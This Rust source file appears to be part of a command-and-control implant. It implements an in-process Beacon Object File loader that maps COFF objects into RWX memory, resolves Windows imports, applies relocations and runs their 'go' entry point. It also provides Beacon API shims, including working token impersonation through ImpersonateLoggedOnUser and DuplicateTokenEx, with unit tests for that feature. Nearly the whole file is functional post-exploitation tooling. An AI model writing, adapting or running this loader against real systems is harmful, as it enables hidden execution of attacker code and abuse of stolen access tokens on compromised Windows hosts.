// bof_support.rs — in-process Beacon Object File (COFF) loader for the agent.
//
// Pipeline: parse the x64 COFF object, map sections into RWX memory, resolve
// external symbols (Beacon API shims below + `LIB$Func` + common DLL exports),
// apply relocations, then call the `go(args, len)` entry point with
// length-prefixed arguments (the Cobalt Strike packing convention).
//
// The Beacon API functions are variadic in C. Rust cannot define C variadics,
// so BeaconPrintf/BeaconFormatPrintf take the maximum number of argument
// slots as ordinary parameters: on x64 the first four go in RCX/RDX/R8/R9
// and the rest on the stack, exactly where a variadic callee reads them.

use crate::ExecResult;
use std::sync::Mutex;

static OUT: Mutex<String> = Mutex::new(String::new());

fn debug_log(msg: &str) {
    if std::env::var_os("ADX_BOF_DEBUG").is_some() {
        eprintln!("[bof] {}", msg);
    }
}

fn append_out(s: &str) {
    debug_log(&format!("out: {}", s.trim_end()));
    if let Ok(mut o) = OUT.lock() {
        o.push_str(s);
    }
}

fn take_out() -> String {
    OUT.lock().map(|mut o| std::mem::take(&mut *o)).unwrap_or_default()
}

// ===================== Beacon API: data parser =====================

#[repr(C)]
pub struct DataP {
    original: *mut u8,
    buffer: *mut u8,
    length: i32,
    size: i32,
}

#[no_mangle]
pub unsafe extern "C" fn BeaconDataParse(dp: *mut DataP, buffer: *const u8, size: i32) {
    if dp.is_null() || buffer.is_null() {
        return;
    }
    // Each argument is packed as [u32 length][data]; there is no global
    // header, so the parser starts right at the first length field.
    (*dp).original = buffer as *mut u8;
    (*dp).buffer = buffer as *mut u8;
    (*dp).length = size;
    (*dp).size = size;
}

#[no_mangle]
pub unsafe extern "C" fn BeaconDataInt(dp: *mut DataP) -> i32 {
    if dp.is_null() {
        return 0;
    }
    let len = std::ptr::read_unaligned((*dp).buffer as *const i32);
    (*dp).buffer = (*dp).buffer.add(4);
    let v = std::ptr::read_unaligned((*dp).buffer as *const i32);
    (*dp).buffer = (*dp).buffer.add(len as usize);
    v
}

#[no_mangle]
pub unsafe extern "C" fn BeaconDataShort(dp: *mut DataP) -> i16 {
    if dp.is_null() {
        return 0;
    }
    let len = std::ptr::read_unaligned((*dp).buffer as *const i32);
    (*dp).buffer = (*dp).buffer.add(4);
    let v = std::ptr::read_unaligned((*dp).buffer as *const i16);
    (*dp).buffer = (*dp).buffer.add(len as usize);
    v
}

#[no_mangle]
pub unsafe extern "C" fn BeaconDataLength(dp: *mut DataP) -> i32 {
    if dp.is_null() {
        return 0;
    }
    let len = std::ptr::read_unaligned((*dp).buffer as *const i32);
    (*dp).buffer = (*dp).buffer.add(4);
    len
}

#[no_mangle]
pub unsafe extern "C" fn BeaconDataExtract(dp: *mut DataP, size: *mut i32) -> *mut u8 {
    if dp.is_null() {
        return std::ptr::null_mut();
    }
    let len = std::ptr::read_unaligned((*dp).buffer as *const i32);
    let data = (*dp).buffer.add(4);
    if !size.is_null() {
        *size = len;
    }
    (*dp).buffer = (*dp).buffer.add(4 + len as usize);
    data
}

#[no_mangle]
pub unsafe extern "C" fn BeaconDataPeek(dp: *mut DataP, size: *mut i32) -> *mut u8 {
    if dp.is_null() {
        return std::ptr::null_mut();
    }
    let len = std::ptr::read_unaligned((*dp).buffer as *const i32);
    if !size.is_null() {
        *size = len;
    }
    (*dp).buffer.add(4)
}

// ===================== Beacon API: output =====================

#[no_mangle]
pub unsafe extern "C" fn BeaconOutput(_typ: u32, data: *const u8, len: usize) {
    if data.is_null() {
        return;
    }
    let slice = std::slice::from_raw_parts(data, len);
    append_out(&String::from_utf8_lossy(slice));
}

unsafe fn format_fmt(fmt: *const u8, args: &[usize]) -> String {
    let mut out = String::new();
    let mut ai = 0usize;
    let mut p = fmt;
    while *p != 0 {
        if *p != b'%' {
            out.push(*p as char);
            p = p.add(1);
            continue;
        }
        p = p.add(1);
        if *p == b'%' {
            out.push('%');
            p = p.add(1);
            continue;
        }
        // flags, width, precision, length modifiers
        while *p != 0 && b"-+ #0123456789.zhjlLIq".contains(&*p) {
            p = p.add(1);
        }
        let conv = *p;
        p = p.add(1);
        let arg = if ai < args.len() { args[ai] } else { 0 };
        ai += 1;
        match conv {
            b's' => {
                if arg != 0 {
                    let mut q = arg as *const u8;
                    while *q != 0 {
                        out.push(*q as char);
                        q = q.add(1);
                    }
                } else {
                    out.push_str("(null)");
                }
            }
            b'd' | b'i' => out.push_str(&(arg as i32).to_string()),
            b'u' => out.push_str(&(arg as u32).to_string()),
            b'x' => out.push_str(&format!("{:x}", arg as u32)),
            b'X' => out.push_str(&format!("{:X}", arg as u32)),
            b'p' => out.push_str(&format!("{:x}", arg)),
            b'c' => out.push((arg as u8) as char),
            _ => {
                out.push('%');
                out.push(conv as char);
            }
        }
    }
    out
}

#[no_mangle]
pub unsafe extern "C" fn BeaconPrintf(
    _typ: u32,
    fmt: *const u8,
    a1: usize,
    a2: usize,
    a3: usize,
    a4: usize,
    a5: usize,
    a6: usize,
) {
    if fmt.is_null() {
        return;
    }
    append_out(&format_fmt(fmt, &[a1, a2, a3, a4, a5, a6]));
}

// ===================== Beacon API: format object =====================

#[repr(C)]
pub struct FormatP {
    original: *mut u8,
    buffer: *mut u8,
    length: i32,
    size: i32,
}

fn fmt_alloc(n: usize) -> *mut u8 {
    if n == 0 {
        return std::ptr::null_mut();
    }
    unsafe {
        match std::alloc::Layout::from_size_align(n, 8) {
            Ok(l) => std::alloc::alloc(l),
            Err(_) => std::ptr::null_mut(),
        }
    }
}

fn fmt_free(p: *mut u8, n: usize) {
    if p.is_null() || n == 0 {
        return;
    }
    unsafe {
        if let Ok(l) = std::alloc::Layout::from_size_align(n, 8) {
            std::alloc::dealloc(p, l);
        }
    }
}

#[no_mangle]
pub unsafe extern "C" fn BeaconFormatAlloc(fp: *mut FormatP, maxsz: i32) {
    if fp.is_null() || maxsz <= 0 {
        return;
    }
    let p = fmt_alloc(maxsz as usize);
    (*fp).original = p;
    (*fp).buffer = p;
    (*fp).length = 0;
    (*fp).size = maxsz;
}

#[no_mangle]
pub unsafe extern "C" fn BeaconFormatReset(fp: *mut FormatP) {
    if fp.is_null() {
        return;
    }
    (*fp).buffer = (*fp).original;
    (*fp).length = 0;
}

unsafe fn fmt_append(fp: *mut FormatP, data: &[u8]) {
    if fp.is_null() || (*fp).original.is_null() {
        return;
    }
    let room = (*fp).size - (*fp).length;
    let n = (data.len() as i32).min(room).max(0) as usize;
    if n > 0 {
        std::ptr::copy_nonoverlapping(data.as_ptr(), (*fp).buffer, n);
        (*fp).buffer = (*fp).buffer.add(n);
        (*fp).length += n as i32;
    }
}

#[no_mangle]
pub unsafe extern "C" fn BeaconFormatFree(fp: *mut FormatP) {
    if fp.is_null() {
        return;
    }
    fmt_free((*fp).original, (*fp).size as usize);
    (*fp).original = std::ptr::null_mut();
    (*fp).buffer = std::ptr::null_mut();
}

#[no_mangle]
pub unsafe extern "C" fn BeaconFormatToString(fp: *mut FormatP, size: *mut i32) -> *mut u8 {
    if fp.is_null() {
        return std::ptr::null_mut();
    }
    if !size.is_null() {
        *size = (*fp).length;
    }
    (*fp).original
}

#[no_mangle]
pub unsafe extern "C" fn BeaconFormatInt(fp: *mut FormatP, value: i32) {
    fmt_append(fp, &value.to_le_bytes());
}

#[no_mangle]
pub unsafe extern "C" fn BeaconFormatPrintf(
    fp: *mut FormatP,
    fmt: *const u8,
    a1: usize,
    a2: usize,
    a3: usize,
    a4: usize,
    a5: usize,
    a6: usize,
) {
    if fmt.is_null() {
        return;
    }
    let text = format_fmt(fmt, &[a1, a2, a3, a4, a5, a6]);
    fmt_append(fp, text.as_bytes());
}

// ===================== Beacon API: misc =====================

#[no_mangle]
pub unsafe extern "C" fn BeaconGetSpawnTo(_buffer: *mut u8, _length: i32) -> i32 {
    // No spawn-to process is configured in this agent.
    0
}

#[link(name = "advapi32")]
extern "system" {
    fn OpenProcessToken(h: isize, access: u32, token: *mut isize) -> i32;
    fn GetTokenInformation(token: isize, class: u32, info: *mut u8, len: u32, ret: *mut u32) -> i32;
    fn ImpersonateLoggedOnUser(token: isize) -> i32;
    fn RevertToSelf() -> i32;
    fn DuplicateTokenEx(
        token: isize,
        desired_access: u32,
        sa: *const std::ffi::c_void,
        level: i32,
        ty: i32,
        out_token: *mut isize,
    ) -> i32;
    fn OpenThreadToken(
        thread: isize,
        access: u32,
        open_as_self: i32,
        token: *mut isize,
    ) -> i32;
}

#[no_mangle]
pub unsafe extern "C" fn BeaconIsAdmin() -> i32 {
    let mut tok = 0isize;
    if OpenProcessToken(GetCurrentProcess(), 0x0008, &mut tok) == 0 {
        return 0;
    }
    let mut elevation: u32 = 0;
    let mut ret = 0u32;
    let ok = GetTokenInformation(
        tok,
        20, // TokenElevation
        &mut elevation as *mut u32 as *mut u8,
        4,
        &mut ret,
    );
    CloseHandle(tok);
    if ok != 0 && elevation != 0 {
        1
    } else {
        0
    }
}

#[no_mangle]
pub unsafe extern "C" fn BeaconUseToken(token: isize) -> i32 {
    // Real token impersonation (Cobalt Strike Beacon API semantics):
    // make the calling thread run under `token` until BeaconRevertToken.
    // Returns TRUE (nonzero) on success, FALSE on failure (GetLastError set).
    if token == 0 {
        return 0;
    }
    let first = ImpersonateLoggedOnUser(token);
    debug_log(&format!("BeaconUseToken({token:#x}) ImpersonateLoggedOnUser={first}"));
    if first != 0 {
        return 1;
    }
    // Primary (process) tokens cannot be impersonated directly; duplicate
    // one into an impersonation token and try again.
    // TOKEN_ASSIGN_PRIMARY|TOKEN_DUPLICATE|TOKEN_IMPERSONATE|TOKEN_QUERY
    const TOKEN_ACCESS: u32 = 0x0001 | 0x0002 | 0x0004 | 0x0008;
    let mut dup: isize = 0;
    // SecurityImpersonation = 2, TokenImpersonation = 1
    if DuplicateTokenEx(
        token,
        TOKEN_ACCESS,
        std::ptr::null(),
        2,
        1,
        &mut dup,
    ) != 0
    {
        let ok = ImpersonateLoggedOnUser(dup);
        debug_log(&format!("BeaconUseToken fallback dup={dup:#x} impersonate={ok}"));
        CloseHandle(dup);
        if ok != 0 {
            return 1;
        }
    } else {
        debug_log("BeaconUseToken fallback DuplicateTokenEx failed");
    }
    0
}

#[no_mangle]
pub unsafe extern "C" fn BeaconRevertToken() {
    // Stop impersonating: restore the thread to the process token.
    let r = RevertToSelf();
    debug_log(&format!("BeaconRevertToken RevertToSelf={r}"));
}

fn beacon_api(name: &str) -> Option<usize> {
    Some(match name {
        "BeaconOutput" => BeaconOutput as usize,
        "BeaconPrintf" => BeaconPrintf as usize,
        "BeaconDataParse" => BeaconDataParse as usize,
        "BeaconDataInt" => BeaconDataInt as usize,
        "BeaconDataShort" => BeaconDataShort as usize,
        "BeaconDataLength" => BeaconDataLength as usize,
        "BeaconDataExtract" => BeaconDataExtract as usize,
        "BeaconDataPeek" => BeaconDataPeek as usize,
        "BeaconFormatAlloc" => BeaconFormatAlloc as usize,
        "BeaconFormatReset" => BeaconFormatReset as usize,
        "BeaconFormatFree" => BeaconFormatFree as usize,
        "BeaconFormatToString" => BeaconFormatToString as usize,
        "BeaconFormatInt" => BeaconFormatInt as usize,
        "BeaconFormatPrintf" => BeaconFormatPrintf as usize,
        "BeaconGetSpawnTo" => BeaconGetSpawnTo as usize,
        "BeaconIsAdmin" => BeaconIsAdmin as usize,
        "BeaconUseToken" => BeaconUseToken as usize,
        "BeaconRevertToken" => BeaconRevertToken as usize,
        _ => return None,
    })
}

// ===================== Win32 helpers for symbol resolution =====================

#[link(name = "kernel32")]
extern "system" {
    fn LoadLibraryA(name: *const u8) -> isize;
    fn GetProcAddress(module: isize, name: *const u8) -> usize;
    fn VirtualAlloc(addr: *mut u8, size: usize, typ: u32, protect: u32) -> *mut u8;
    fn GetCurrentProcess() -> isize;
    fn GetCurrentThread() -> isize;
    fn CloseHandle(h: isize) -> i32;
}

fn cstr_at(data: &[u8], off: usize) -> String {
    let end = data[off..].iter().position(|&b| b == 0).map(|p| off + p).unwrap_or(data.len());
    String::from_utf8_lossy(&data[off..end]).to_string()
}

fn load_dll(name: &str) -> isize {
    let mut n = name.as_bytes().to_vec();
    n.push(0);
    unsafe { LoadLibraryA(n.as_ptr()) }
}

fn proc_addr(h: isize, name: &str) -> usize {
    let mut n = name.as_bytes().to_vec();
    n.push(0);
    unsafe { GetProcAddress(h, n.as_ptr()) }
}

const COMMON_DLLS: &[&str] = &[
    "kernel32.dll", "ntdll.dll", "msvcrt.dll", "ucrtbase.dll", "ws2_32.dll",
    "advapi32.dll", "user32.dll", "ole32.dll", "oleaut32.dll", "shell32.dll",
    "shlwapi.dll", "iphlpapi.dll", "crypt32.dll", "bcrypt.dll", "dbghelp.dll",
    "version.dll", "winhttp.dll", "wininet.dll", "psapi.dll", "secur32.dll",
    "netapi32.dll", "mpr.dll", "credui.dll", "wldap32.dll", "gdi32.dll",
];

fn resolve_external(name: &str) -> Result<usize, String> {
    // Strip a leading underscore (cdecl decoration on 32-bit style names).
    let n = name.strip_prefix('_').filter(|r| !r.starts_with("imp_")).unwrap_or(name);
    if let Some(a) = beacon_api(n) {
        return Ok(a);
    }
    // "LIB$Func" convention used by Cobalt Strike BOFs.
    if let Some((lib, func)) = n.split_once('$') {
        let dll = if lib.to_lowercase().ends_with(".dll") {
            lib.to_string()
        } else {
            format!("{}.dll", lib)
        };
        let h = load_dll(&dll);
        if h != 0 {
            let a = proc_addr(h, func);
            if a != 0 {
                return Ok(a);
            }
        }
        return Err(format!("cannot resolve {}!{}", dll, func));
    }
    for dll in COMMON_DLLS {
        let h = load_dll(dll);
        if h != 0 {
            let a = proc_addr(h, n);
            if a != 0 {
                return Ok(a);
            }
        }
    }
    Err(format!("unresolved BOF import: {}", name))
}

// ===================== COFF loader =====================

fn u16at(d: &[u8], o: usize) -> u16 {
    u16::from_le_bytes([d[o], d[o + 1]])
}
fn u32at(d: &[u8], o: usize) -> u32 {
    u32::from_le_bytes([d[o], d[o + 1], d[o + 2], d[o + 3]])
}

struct Section {
    size: usize,
    raw_ptr: usize,
    raw_size: usize,
    reloc_ptr: usize,
    nreloc: usize,
    base: usize,
}

struct Sym {
    name: String,
    value: u32,
    section: i16,
}

pub fn run_bof(coff: &[u8], args: &str) -> ExecResult {
    debug_log(&format!("loader entered: {} bytes, args '{}'", coff.len(), args));
    take_out();
    match unsafe { run_inner(coff, args) } {
        Ok(()) => {
            let out = take_out();
            ExecResult {
                output: if out.is_empty() { "[bof executed, no output]".to_string() } else { out },
                status: "ok",
                download: None,
            }
        }
        Err(e) => ExecResult { output: format!("bof: {}", e), status: "error", download: None },
    }
}

unsafe fn run_inner(coff: &[u8], args: &str) -> Result<(), String> {
    if coff.len() < 20 {
        return Err("not a COFF object".into());
    }
    let machine = u16at(coff, 0);
    if machine != 0x8664 {
        return Err(format!("unsupported COFF machine 0x{:04x} (need x86_64)", machine));
    }
    let nsect = u16at(coff, 2) as usize;
    let symptr = u32at(coff, 8) as usize;
    let nsym = u32at(coff, 12) as usize;
    let optsize = u16at(coff, 16) as usize;
    let secoff = 20 + optsize;

    let mut sections = Vec::with_capacity(nsect);
    for i in 0..nsect {
        let o = secoff + i * 40;
        if o + 40 > coff.len() {
            return Err("truncated COFF section table".into());
        }
        let vsize = u32at(coff, o + 8) as usize;
        let raw_size = u32at(coff, o + 16) as usize;
        let raw_ptr = u32at(coff, o + 20) as usize;
        let reloc_ptr = u32at(coff, o + 24) as usize;
        let nreloc = u16at(coff, o + 32) as usize;
        sections.push(Section {
            size: vsize.max(raw_size),
            raw_ptr,
            raw_size,
            reloc_ptr,
            nreloc,
            base: 0,
        });
    }

    // One RWX region for all sections (BOFs use REL32 relocations, so the
    // sections must be within 2 GB of each other).
    let total: usize = sections.iter().map(|s| (s.size + 15) & !15).sum::<usize>().max(0x1000);
    let region = VirtualAlloc(std::ptr::null_mut(), total, 0x3000, 0x40); // COMMIT|RESERVE, RWX
    if region.is_null() {
        return Err("VirtualAlloc(RWX) failed".into());
    }
    let mut off = 0usize;
    for s in &mut sections {
        s.base = region as usize + off;
        if s.raw_size > 0 && s.raw_ptr + s.raw_size <= coff.len() {
            std::ptr::copy_nonoverlapping(
                coff.as_ptr().add(s.raw_ptr),
                s.base as *mut u8,
                s.raw_size,
            );
        }
        off += (s.size + 15) & !15;
    }

    // Symbol table (aux entries are skipped but keep index alignment).
    let mut syms: Vec<Sym> = Vec::with_capacity(nsym);
    let strtab = symptr + nsym * 18;
    let mut i = 0;
    while i < nsym {
        let o = symptr + i * 18;
        if o + 18 > coff.len() {
            break;
        }
        let name = if coff[o..o + 4] == [0, 0, 0, 0] {
            let so = u32at(coff, o + 4) as usize;
            if strtab + so < coff.len() {
                cstr_at(coff, strtab + so)
            } else {
                String::new()
            }
        } else {
            let end = coff[o..o + 8].iter().position(|&b| b == 0).unwrap_or(8);
            String::from_utf8_lossy(&coff[o..o + end]).to_string()
        };
        let value = u32at(coff, o + 8);
        let section = i16::from_le_bytes([coff[o + 12], coff[o + 13]]);
        let naux = coff[o + 17] as usize;
        syms.push(Sym { name, value, section });
        for _ in 0..naux {
            syms.push(Sym { name: String::new(), value: 0, section: 0 });
        }
        i += 1 + naux;
    }

    // Symbol addresses.
    debug_log(&format!("mapped {} sections at {:#x}, {} symbols", sections.len(), region as usize, syms.len()));
    let mut sym_addr = vec![0usize; syms.len()];
    for (idx, s) in syms.iter().enumerate() {
        if s.section > 0 && (s.section as usize) <= sections.len() {
            sym_addr[idx] = sections[s.section as usize - 1].base + s.value as usize;
        }
    }
    // External symbols: __imp_X gets a pointer slot holding the address of X.
    let mut slots: Vec<Box<usize>> = Vec::new();
    for (idx, s) in syms.iter().enumerate() {
        if s.section != 0 || s.name.is_empty() {
            continue;
        }
        if let Some(real) = s.name.strip_prefix("__imp_") {
            let addr = resolve_external(real)?;
            let slot = Box::new(addr);
            sym_addr[idx] = &*slot as *const usize as usize;
            slots.push(slot);
        } else {
            sym_addr[idx] = resolve_external(&s.name)?;
        }
    }

    // Relocations.
    debug_log("applying relocations");
    for s in &sections {
        for r in 0..s.nreloc {
            let o = s.reloc_ptr + r * 10;
            if o + 10 > coff.len() {
                return Err("truncated relocation table".into());
            }
            let vaddr = u32at(coff, o) as usize;
            let symidx = u32at(coff, o + 4) as usize;
            let rtype = u16at(coff, o + 8);
            if symidx >= sym_addr.len() {
                return Err("relocation references bad symbol".into());
            }
            let target = sym_addr[symidx];
            if target == 0 {
                return Err(format!("relocation for unresolved symbol '{}'", syms[symidx].name));
            }
            let patch = s.base + vaddr;
            match rtype {
                0x01 => {
                    // IMAGE_REL_AMD64_ADDR64
                    let p = patch as *mut u64;
                    *p = p.read_unaligned().wrapping_add(target as u64);
                }
                0x02 | 0x03 => {
                    // ADDR32 / ADDR32NB
                    let p = patch as *mut u32;
                    *p = p.read_unaligned().wrapping_add(target as u32);
                }
                0x04..=0x09 => {
                    // REL32 (+1..+5): target - (patch + 4 + extra)
                    let extra = (rtype - 0x04) as usize;
                    let p = patch as *mut i32;
                    let next = patch + 4 + extra;
                    *p = (*p).wrapping_add((target as i64 - next as i64) as i32);
                }
                0x0A => {
                    // SECTION: add the 1-based section index of the target
                    let p = patch as *mut u16;
                    let sec = syms[symidx].section.max(1) as u16;
                    *p = p.read_unaligned().wrapping_add(sec);
                }
                0x0B => {
                    // SECREL: offset within the target's section
                    let p = patch as *mut u32;
                    let sec_base = if syms[symidx].section > 0 {
                        sections[syms[symidx].section as usize - 1].base
                    } else {
                        0
                    };
                    *p = p.read_unaligned().wrapping_add(target.wrapping_sub(sec_base) as u32);
                }
                other => return Err(format!("unsupported relocation type 0x{:x}", other)),
            }
        }
    }

    // Entry point.
    let go_idx = syms
        .iter()
        .position(|s| s.name == "go" || s.name == "_go")
        .ok_or("BOF has no 'go' entry point")?;
    let go = sym_addr[go_idx];
    if go == 0 {
        return Err("'go' entry point unresolved".into());
    }

    // Pack arguments (4-byte LE length + bytes per argument). The trailing
    // NUL is a sentinel for BOFs that print the argument as a C string; it is
    // not counted in the length passed to `go`.
    let mut packed = Vec::new();
    let ab = args.as_bytes();
    packed.extend_from_slice(&(ab.len() as u32).to_le_bytes());
    packed.extend_from_slice(ab);
    packed.push(0);

    let f: extern "C" fn(*const u8, i32) = std::mem::transmute(go);
    debug_log(&format!("calling go at {:#x} with {} arg bytes", go, packed.len() - 1));
    f(packed.as_ptr(), (packed.len() - 1) as i32);
    debug_log("go returned");
    Ok(())
}

#[cfg(test)]
mod token_tests {
    use super::*;

    const TOKEN_QUERY: u32 = 0x0008;
    const TOKEN_DUPLICATE: u32 = 0x0002;

    fn thread_token_type() -> Option<u32> {
        unsafe {
            let mut tok: isize = 0;
            if OpenThreadToken(GetCurrentThread(), TOKEN_QUERY, 0, &mut tok) == 0 {
                return None;
            }
            let mut ty: u32 = 0;
            let mut ret: u32 = 0;
            let ok = GetTokenInformation(tok, 8 /* TokenType */, &mut ty as *mut u32 as *mut u8, 4, &mut ret);
            CloseHandle(tok);
            if ok != 0 { Some(ty) } else { None }
        }
    }

    #[test]
    fn use_token_rejects_null_and_invalid() {
        unsafe {
            assert_eq!(BeaconUseToken(0), 0, "null token must fail");
            assert_eq!(BeaconUseToken(0x7fff_ffffusize as isize), 0, "bogus handle must fail");
        }
        // still ourselves (primary, no thread token leaked)
        // thread_token_type() is None when no impersonation is active
        assert_eq!(thread_token_type(), None);
    }

    #[test]
    fn use_and_revert_token_roundtrip() {
        unsafe {
            // Own primary token -> duplicate to impersonation token.
            let mut proc_tok: isize = 0;
            assert_ne!(
                OpenProcessToken(GetCurrentProcess(), TOKEN_DUPLICATE | TOKEN_QUERY, &mut proc_tok),
                0,
                "OpenProcessToken failed"
            );
            let mut dup: isize = 0;
            let dup_ok = DuplicateTokenEx(
                proc_tok,
                TOKEN_DUPLICATE | TOKEN_QUERY | 0x0004,
                std::ptr::null(),
                2, // SecurityImpersonation
                1, // TokenImpersonation
                &mut dup,
            );
            assert_ne!(dup_ok, 0, "DuplicateTokenEx failed");
            assert_eq!(thread_token_type(), None, "no thread token before impersonation");

            assert_eq!(BeaconUseToken(dup), 1, "BeaconUseToken must succeed");
            assert_eq!(
                thread_token_type(),
                Some(2),
                "thread token type must be TokenImpersonation (2) while impersonating"
            );

            BeaconRevertToken();
            assert_eq!(
                thread_token_type(),
                None,
                "thread token must be gone after BeaconRevertToken"
            );

            CloseHandle(dup);
            CloseHandle(proc_tok);
        }
    }
}
